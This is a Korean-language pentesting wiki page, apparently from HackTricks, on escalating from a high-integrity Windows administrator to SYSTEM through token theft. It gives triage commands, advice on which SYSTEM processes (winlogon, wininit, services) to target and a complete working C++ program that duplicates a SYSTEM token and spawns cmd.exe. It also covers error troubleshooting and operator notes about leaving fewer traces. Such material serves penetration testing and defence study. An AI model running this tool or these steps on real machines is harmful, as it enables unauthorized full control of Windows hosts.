# <span class="translation-source-anchor" id="seimpersonate-from-high-to-system"></span>SeImpersonate: High에서 System으로

{{#include ../../banners/hacktricks-training.md}}

이 페이지에서는 **수동** 방식으로 **높은 무결성 수준의 관리자 프로세스**에서 **`NT AUTHORITY\SYSTEM`** 으로 이동하는 방법을 설명합니다. 이 방법은 **보호되지 않은 SYSTEM 프로세스를 열고, 해당 프로세스의 토큰을 복제한 다음, 그 토큰으로 자식 프로세스를 생성**합니다.

**`SeImpersonatePrivilege`** / **`SeAssignPrimaryTokenPrivilege`** 만 있고 **적절한 SYSTEM 프로세스를 열 수 없다면**, 일반적으로 **Potato / 명명된 파이프** 방식이 더 안정적입니다.

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

원하는 것이 단순한 `SYSTEM` 권한이 아니라 **가능한 한 많은 권한이 있는 SYSTEM 토큰**이라면, 다음 항목도 확인하세요.

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>빠른 초기 점검

토큰을 탈취하기 전에 현재 컨텍스트를 빠르게 확인하세요.

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege SeAssignPrimaryTokenPrivilege"
```

실무 참고 사항:

- **높은 무결성 수준**의 관리자 토큰이면 대개 **`SeDebugPrivilege`를 활성화**하고 보호되지 않은 여러 SYSTEM 프로세스를 열 수 있습니다.
- 호출자에게 **`CreateProcessWithTokenW`를 사용하려면 `SeImpersonatePrivilege`가 필요합니다** . 이 API가 `1314` 오류로 실패하면, SYSTEM 기본 토큰을 복제한 후 `CreateProcessAsUserW`를 사용하세요.
- 최신 Windows에서는 **`lsass.exe`가 대상 프로세스로 적합하지 않은 경우가 많습니다** . `SeDebugPrivilege`가 있는 관리자라도 **LSA 보호 / PPL** 때문에 접근이 차단되기 때문입니다. 대신 SYSTEM으로 실행 중인 **`winlogon.exe`**, **`wininit.exe`**, **`services.exe`** 또는 초기에 실행되는 **`svchost.exe`** 를 선택하세요.
- SYSTEM 프로세스라고 해서 모두 토큰이 똑같이 유용한 것은 아닙니다. SYSTEM 권한을 얻었지만 일부 권한이 빠져 있다면, 기법이 작동하지 않는다고 단정하지 말고 다른 SYSTEM 프로세스를 시도해 보세요.

## <span class="translation-source-anchor" id="pick-the-pid-carefully"></span>PID를 신중하게 선택하세요

안정적으로 작동하게 하는 가장 쉬운 방법은 **관리자가 프로세스를 조회하고 해당 토큰을 복제할 수 있도록 DACL이 설정된 SYSTEM 프로세스를 선택하는 것**입니다.

먼저 테스트하기 좋은 후보:

- `winlogon.exe`
- `wininit.exe`
- `services.exe`
- SYSTEM으로 실행 중인 초기 `svchost.exe` 인스턴스 일부

기본적으로 다음은 피하세요:

- **RunAsPPL / LSA 보호**가 활성화된 호스트의 `lsass.exe`
- `SeDebugPrivilege`를 활성화한 뒤에도 `Access denied`을 반환하는 보호된 프로세스 또는 보안상 중요한 프로세스

권한을 높여 실행한 **Process Explorer** 또는 **Process Hacker**로 후보 프로세스와 토큰/ACL을 확인할 수 있습니다.

### <span class="translation-source-anchor" id="code"></span>코드

다음 코드는 [이 액세스 토큰 관련 문서](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962)에서 가져왔습니다. 이 코드는 **인수로 프로세스 ID를 받아** 해당 프로세스의 **사용자 계정으로** 명령 셸을 시작합니다.<sup>[[3]](#references)</sup>\
높은 무결성 수준의 프로세스에서 실행하면 **System으로 실행 중인 프로세스의 PID** (예: `winlogon`, `wininit`)를 지정하고 SYSTEM 권한으로 `cmd.exe`를 실행할 수 있습니다.<sup>[[3]](#references)</sup>

```cpp
impersonateuser.exe 1234
```

```cpp:impersonateuser.cpp
// From https://securitytimes.medium.com/understanding-and-abusing-access-tokens-part-ii-b9069f432962

#include <windows.h>
#include <iostream>
#include <Lmcons.h>
BOOL SetPrivilege(
	HANDLE hToken,          // access token handle
	LPCTSTR lpszPrivilege,  // name of privilege to enable/disable
	BOOL bEnablePrivilege   // to enable or disable privilege
)
{
	TOKEN_PRIVILEGES tp;
	LUID luid;
	if (!LookupPrivilegeValue(
		NULL,            // lookup privilege on local system
		lpszPrivilege,   // privilege to lookup
		&luid))        // receives LUID of privilege
	{
		printf("[-] LookupPrivilegeValue error: %u\n", GetLastError());
		return FALSE;
	}
	tp.PrivilegeCount = 1;
	tp.Privileges[0].Luid = luid;
	if (bEnablePrivilege)
		tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
	else
		tp.Privileges[0].Attributes = 0;
	// Enable the privilege or disable all privileges.
	if (!AdjustTokenPrivileges(
		hToken,
		FALSE,
		&tp,
		sizeof(TOKEN_PRIVILEGES),
		(PTOKEN_PRIVILEGES)NULL,
		(PDWORD)NULL))
	{
		printf("[-] AdjustTokenPrivileges error: %u\n", GetLastError());
		return FALSE;
	}
	if (GetLastError() == ERROR_NOT_ALL_ASSIGNED)
	{
		printf("[-] The token does not have the specified privilege. \n");
		return FALSE;
	}
	return TRUE;
}
std::string get_username()
{
	TCHAR username[UNLEN + 1];
	DWORD username_len = UNLEN + 1;
	GetUserName(username, &username_len);
	std::wstring username_w(username);
	std::string username_s(username_w.begin(), username_w.end());
	return username_s;
}
int main(int argc, char** argv) {
	// Print whoami to compare to thread later
	printf("[+] Current user is: %s\n", (get_username()).c_str());
	// Grab PID from command line argument
	char* pid_c = argv[1];
	DWORD PID_TO_IMPERSONATE = atoi(pid_c);
	// Initialize variables and structures
	HANDLE tokenHandle = NULL;
	HANDLE duplicateTokenHandle = NULL;
	STARTUPINFO startupInfo;
	PROCESS_INFORMATION processInformation;
	ZeroMemory(&startupInfo, sizeof(STARTUPINFO));
	ZeroMemory(&processInformation, sizeof(PROCESS_INFORMATION));
	startupInfo.cb = sizeof(STARTUPINFO);
	// Add SE debug privilege
	HANDLE currentTokenHandle = NULL;
	BOOL getCurrentToken = OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &currentTokenHandle);
	if (SetPrivilege(currentTokenHandle, L"SeDebugPrivilege", TRUE))
	{
		printf("[+] SeDebugPrivilege enabled!\n");
	}
	// Call OpenProcess(), print return code and error code
	HANDLE processHandle = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, true, PID_TO_IMPERSONATE);
	if (GetLastError() == NULL)
		printf("[+] OpenProcess() success!\n");
	else
	{
		printf("[-] OpenProcess() Return Code: %i\n", processHandle);
		printf("[-] OpenProcess() Error: %i\n", GetLastError());
	}
	// Call OpenProcessToken(), print return code and error code
	BOOL getToken = OpenProcessToken(processHandle, MAXIMUM_ALLOWED, &tokenHandle);
	if (GetLastError() == NULL)
		printf("[+] OpenProcessToken() success!\n");
	else
	{
		printf("[-] OpenProcessToken() Return Code: %i\n", getToken);
		printf("[-] OpenProcessToken() Error: %i\n", GetLastError());
	}
	// Impersonate user in a thread
	BOOL impersonateUser = ImpersonateLoggedOnUser(tokenHandle);
	if (GetLastError() == NULL)
	{
		printf("[+] ImpersonatedLoggedOnUser() success!\n");
		printf("[+] Current user is: %s\n", (get_username()).c_str());
		printf("[+] Reverting thread to original user context\n");
		RevertToSelf();
	}
	else
	{
		printf("[-] ImpersonatedLoggedOnUser() Return Code: %i\n", getToken);
		printf("[-] ImpersonatedLoggedOnUser() Error: %i\n", GetLastError());
	}
	// Call DuplicateTokenEx(), print return code and error code
	BOOL duplicateToken = DuplicateTokenEx(tokenHandle, MAXIMUM_ALLOWED, NULL, SecurityImpersonation, TokenPrimary, &duplicateTokenHandle);
	if (GetLastError() == NULL)
		printf("[+] DuplicateTokenEx() success!\n");
	else
	{
		printf("[-] DuplicateTokenEx() Return Code: %i\n", duplicateToken);
		printf("[-] DupicateTokenEx() Error: %i\n", GetLastError());
	}
	// Call CreateProcessWithTokenW(), print return code and error code
	BOOL createProcess = CreateProcessWithTokenW(duplicateTokenHandle, LOGON_WITH_PROFILE, L"C:\\Windows\\System32\\cmd.exe", NULL, 0, NULL, NULL, &startupInfo, &processInformation);
	if (GetLastError() == NULL)
		printf("[+] Process spawned!\n");
	else
	{
		printf("[-] CreateProcessWithTokenW Return Code: %i\n", createProcess);
		printf("[-] CreateProcessWithTokenW Error: %i\n", GetLastError());
	}
	return 0;
}
```

## <span class="translation-source-anchor" id="useful-api--access-right-notes"></span>유용한 API / 액세스 권한 참고 사항

예제에서는 `MAXIMUM_ALLOWED`을 사용하지만, 실제 작업에서는 필요한 최소 권한을 기억해 두는 것이 유용합니다.

- `OpenProcessToken()`을 사용하려면 **프로세스 핸들**을 **`PROCESS_QUERY_LIMITED_INFORMATION`** 권한으로 연 상태여야 합니다.
- `CreateProcessWithTokenW()`을 사용하려면 **기본 토큰 핸들**에 **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`** 권한이 있어야 합니다.<sup>[[1]](#references)</sup>
- `DuplicateTokenEx()`는 **주 토큰** (`TokenPrimary`)을 생성해야 하며, 가장 토큰만 생성해서는 안 됩니다.
- 이미 SYSTEM으로 가장했는데도 `CreateProcessWithTokenW()`가 `1314` 오류와 함께 계속 실패한다면 대신 `CreateProcessAsUserW()`를 사용해 보세요.

즉, 토큰을 조회하는 데 필요한 권한만 요청하는 것보다 **대상 프로세스를 `PROCESS_ALL_ACCESS` 권한으로 여는 것은 대개 불필요하며 더 많은 흔적을 남깁니다** .

## <span class="translation-source-anchor" id="error"></span>오류

때로는 System으로 가장을 시도해도 작동하지 않고 다음과 같은 출력이 표시될 수 있습니다.

```cpp
[+] OpenProcess() success!
[+] OpenProcessToken() success!
[-] ImpersonatedLoggedOnUser() Return Code: 1
[-] ImpersonatedLoggedOnUser() Error: 5
[-] DuplicateTokenEx() Return Code: 0
[-] DupicateTokenEx() Error: 5
[-] CreateProcessWithTokenW Return Code: 0
[-] CreateProcessWithTokenW Error: 1326
```

이는 높은 무결성 수준으로 실행 중이더라도 해당 대상 프로세스/토큰에 대한 **권한이 충분하지 않다**는 뜻입니다.\
현재 관리자 계정이 `svchost.exe` 프로세스에 대해 가진 권한을 **Process Explorer**로 확인해 보겠습니다(또는 **Process Hacker**를 사용해도 됩니다).

1. `svchost.exe` 프로세스를 선택합니다.
2. 마우스 오른쪽 버튼 클릭 --> 속성
3. "보안" 탭에서 오른쪽 아래의 "사용 권한" 버튼을 클릭합니다.
4. "고급"을 클릭합니다.
5. "Administrators"를 선택하고 "편집"을 클릭합니다.
6. "고급 사용 권한 표시"를 클릭합니다.

![코드 - 오류: 6. "고급 사용 권한 표시"를 클릭합니다](<../../images/image (437).png>)

앞의 이미지에는 선택한 프로세스에 대해 "Administrators"가 가진 모든 권한이 나와 있습니다(`svchost.exe`의 경우처럼 "Query" 권한만 가진 것을 확인할 수 있습니다).

"Administrators"가 `winlogon.exe`에 대해 가진 권한을 확인해 보세요.

![코드 - 오류: "Administrators"가 winlogon.exe에 대해 가진 권한 확인](<../../images/image (1102).png>)

해당 프로세스에서 "Administrators"는 "메모리 읽기"와 "사용 권한 읽기"를 할 수 있으며, 이 권한으로 프로세스가 사용하는 토큰을 가장할 수 있을 가능성이 있습니다.

### <span class="translation-source-anchor" id="common-failure-causes"></span>일반적인 실패 원인

- **`OpenProcess()` / `OpenProcessToken()` -> `5 (Access denied)`**: 프로세스 DACL이 액세스를 차단하거나 대상이 **보호됨/PPL** 상태입니다. 다른 SYSTEM 프로세스를 선택하세요.
- **`DuplicateTokenEx()` -> `5 (Access denied)`**: 토큰 핸들을 충분한 권한 없이 열었거나 대상 토큰의 DACL이 복제를 차단합니다.
- **`CreateProcessWithTokenW()` -> `1314`**: 호출자에게 현재 **`SeImpersonatePrivilege`** 권한이 활성화되어 있지 않습니다. 먼저 활성화하거나, 복제된 기본 토큰으로 `CreateProcessAsUserW()`를 사용해 보세요.
- **`CreateProcessWithTokenW()` -> `1326`** 오류가 이전에도 발생했다면, 대개 앞선 토큰 복제/가장 단계가 실패해 자식 프로세스를 시작하는 데 사용할 수 있는 기본 토큰이 없다는 뜻입니다.

## <span class="translation-source-anchor" id="operator-notes"></span>실행자 참고 사항

- 이 기법은 이미 **로컬 관리자 권한 + 높은 무결성 수준**을 갖추고 있고, 서비스나 명명된 파이프 강제 유도 체인을 만들지 않고 SYSTEM 권한을 빠르게 수동으로 얻으려는 경우에 유용합니다.
- 보안이 강화된 Windows 11 / Server 환경에서는 **LSA 보호가 점점 더 일반화되고 있어**, `lsass.exe`를 항상 읽을 수 있다고 가정하는 워크플로는 취약합니다. **`winlogon.exe` / `wininit.exe` / `services.exe`를 먼저 시도하는 편이 대체로 낫습니다**.<sup>[[2]](#references)</sup>
- 권한이 상승된 관리자 데스크톱이 아니라 **서비스 계정** 컨텍스트에 있는 경우라면, 이 페이지의 기법보다 **Potato 계열**이 대체로 더 적합합니다.



## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Microsoft: CreateProcessWithTokenW](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [SensePost: LSASS에 접근하지 않고 Windows 토큰을 악용해 Active Directory를 침해하기](https://sensepost.com/blog/2022/abusing-windows-tokens-to-compromise-active-directory-without-touching-lsass/)
- [3] [프로세스 토큰 이해 및 악용 — 2부](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962)

{{#include ../../banners/hacktricks-training.md}}
